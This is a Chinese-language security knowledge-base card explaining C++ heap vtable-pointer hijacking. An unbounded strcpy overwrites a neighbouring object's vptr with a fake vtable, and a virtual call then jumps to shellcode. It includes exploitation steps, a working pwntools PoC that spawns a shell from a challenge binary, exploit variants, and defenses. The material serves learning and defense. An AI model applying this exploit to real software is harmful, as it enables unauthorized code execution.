---
id: binary-pwn-heap-cpp-vtable-pointer-overflow-fake-vtable-shellcode
title: C++ 堆对象虚表指针堆溢出劫持：把 vptr 覆盖为 name 缓冲区中的伪虚表地址，虚调用直跳 shellcode
type: scenario
domain: binary
path: binary/pwn/heap
technique: cpp-heap-vtable-pointer-overwrite-fake-vtable-shellcode
tags:
- pwn
- heap
- cpp
- vtable
- virtual-call
- heap-overflow
- shellcode
- nx-disabled
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1371
  verified_at: '2026-12-18T17:48:17+08:00'
  notes: 已对照原文文字与本地截图核对：Dog 虚表 0x403130（0x403138 typeinfo、0x403140 speak）、strcpy(name,str.c_str()) 堆溢出、animallist[idx]->speak() 虚调用、nameofzoo=0x605420、fake_vptr=nameofzoo+len(shellcode)、add_dog('c'*72+p64(fake_vptr))、listen(0) 触发均一致；卡内无题目/比赛名。
url: /docs/binary/pwn/heap/binary-pwn-heap-cpp-vtable-pointer-overflow-fake-vtable-shellcode/
draft: false
kb_aliases:
- C++ 虚表指针堆溢出
- vptr 覆写指向伪虚表
- 虚函数调用劫持到 shellcode
- 堆对象 vtable 劫持
---

## 一句话结论

C++ 程序把多态对象分配在堆上、且构造函数里的 `strcpy` 往对象内的 `name` 成员无界拷贝时，可跨对象溢出改写相邻对象的第一个 8 字节（vptr）指向可控缓冲区里的“伪虚表”，把虚表槽填成可执行 shellcode 的地址；随后调用 `obj->speak()` 之类的虚函数就会经 `[vptr]` 间接跳到 shellcode（NX 关闭/RWX 段时最直接）。

## 原理

- C++ 多态对象的内存布局：对象首部是一个指向虚表的指针（vptr）；虚表形如 `[offset_to_top][typeinfo*][&Dog::speak][&Dog::info]`，`vptr` 指向第一个虚函数槽（如 `0x403140`）。虚调用 `obj->speak()` 编成 `mov rax,[obj]; call qword ptr [rax]`——即“取对象首 8 字节 → 调用该地址处的函数指针”。
- `Dog(string str, int w)` 里 `strcpy(name, str.c_str())` 没有长度检查：name 是对象内定长字符数组，超长输入会写穿本对象、覆盖堆上相邻对象的 vptr（甚至 mallopt 后被复用的对象）。
- 只要能把 vptr 改成一个指向“我们可控且内容已知”的地址，且该地址第一个 qword 是目标函数地址，下一次虚调用就跳转过去。把 shellcode 放进全局可执行缓冲区（NX 关闭/RWX 段，如全局 name 缓冲区 `g_name_buf`），在 shellcode 后紧跟 `p64(g_name_buf)`，令 `fake_vptr = g_name_buf + len(shellcode)`，则 `[fake_vptr] == g_name_buf` → 虚调用跳到 shellcode 起始处。
- 堆利用布局：先 `add` 两个对象（各占一块），再 `remove(0)` 释放第一个；随后再 `add` 一个 name 超长的对象，使 `strcpy` 的溢出字节正好落在被复用的对象/相邻对象 vptr 上；`animallist[idx]` 仍保存着该对象指针，`speak()`/`listen()` 按索引调用 `animallist[idx]->speak()` 触发。
- 为什么可行：程序只用“对象指针数组”管理动物对象，删除后数组槽/堆块复用没有清空校验，且 `strcpy` 溢出与虚调用两步存在同一程序内，不依赖 libc 地址。

## 触发条件

- 64 位 C++ 程序，开启 Canary 也可（本路不碰栈 canary），但 NX 关闭或存在可写可执行段（RWX）。
- 堆上分配的类含虚函数（虚表可识别，如 `Dog::speak` 在 vtable 第 0 槽），构造函数用 `strcpy` 等无界拷贝到对象内 `name` 成员 → 堆溢出。
- 存在可控的全局可执行缓冲区（如读入 shellcode 的全局 name 缓冲区）与按索引调用虚函数的入口。
- 无 PIE 或已知 vtable/全局缓冲区地址。

## 利用步骤

1. 用 IDA/`x/20gx` 找 Dog 虚表（如 `0x403130`：`0x403138` 是 typeinfo、`0x403140` 是 `Dog::speak`），确认对象布局：`[vptr][name 数组...][weight]`。
2. 向全局 name 缓冲区写入 `shellcode + p64(g_name_buf)`；记 `fake_vptr = g_name_buf + len(shellcode)`（此时 `[fake_vptr] == g_name_buf`，即伪虚表第一槽指向 shellcode）。
3. `add` 两个对象（如 name 8 字节、weight 0/1），再 `remove(0)` 释放第一个对象；确认堆块被放回 fastbin/tcache。
4. 再 `add` 一个 name 为 `b'c'*72 + p64(fake_vptr)` 的对象：`strcpy` 溢出把复用块的相邻对象 vptr 覆盖为 `fake_vptr`。
5. 调用 `listen(0)`（即 `animallist[0]->speak()`）触发虚调用 → `call [fake_vptr]` → `g_name_buf` 处 shellcode 执行 → `shellcraft.sh()` 拿 shell。

## PoC

```python
from pwn import *
context(arch='amd64', os='linux')
p = process('./chall')
shellcode = asm(shellcraft.sh())
g_name_buf = 0x605420                # 全局 name 缓冲区（按实际二进制替换）

def add(name, weight):
    p.recvuntil(b':'); p.sendline(b'1')
    p.recvuntil(b':'); p.sendline(name)
    p.recvuntil(b':'); p.sendline(str(weight).encode())
def remove(idx):
    p.recvuntil(b':'); p.sendline(b'5')
    p.recvuntil(b':'); p.sendline(str(idx).encode())
def listen(idx):
    p.recvuntil(b':'); p.sendline(b'3')
    p.recvuntil(b':'); p.sendline(str(idx).encode())

p.recvuntil(b':'); p.sendline(shellcode + p64(g_name_buf))   # 首输入写全局 name 缓冲区
add(b'a'*8, 0); add(b'b'*8, 1)
remove(0)
fake_vptr = g_name_buf + len(shellcode)                       # 伪虚表：首槽 p64(g_name_buf)
add(b'c'*72 + p64(fake_vptr), 2)                             # strcpy 溢出覆盖对象 vptr
listen(0)                                                    # animallist[0]->speak() -> [fake_vptr] -> shellcode
p.interactive()
```

（exp 与堆布局见该样本分析截图；地址按实际二进制替换。）

## 变体与关联

- 变体：没有 RWX 页时可把 vptr 指到 libc 中的 one_gadget 或 `system`，并让对象字段充当 `/bin/sh` 参数；或用虚表槽写 `setcontext`/栈迁移 gadget。
- 变体：C++ 对象虚表劫持也可以是栈对象被溢出（[[binary-pwn-stack-cpp-unwind-destructor-vtable-hijack-skip-canary]]、[[binary-pwn-stack-win-gs-vtable-overwrite-bypass]]），或虚表低字节类型混淆（[[binary-pwn-heap-cpp-abs-intmin-vtable-2byte-swap-type-confusion-arbitrary-rw]]）。
- 关联：[[binary-pwn-heap-upx-uaf-func-table-heap-shellcode]]（函数表指针劫持到堆 shellcode）、[[binary-pwn-heap-adjacent-chunk-funcptr-overwrite]]（相邻 chunk 函数指针覆盖）。

## 检测与防御

- 防御：`strcpy`/`sprintf` 改 `strncpy`/`snprintf` 并校验长度；开启 NX（RWX 段清理）、PIE、ASLR、Canary；C++ 成员用 `std::string`；删对象后清空列表槽位。
- 检测：静态审计 C++ 构造函数里的无界字符串拷贝到对象内定长数组；运行时监控虚表指针落入堆/数据区（vptr 指向可写段）以及异常跳转。
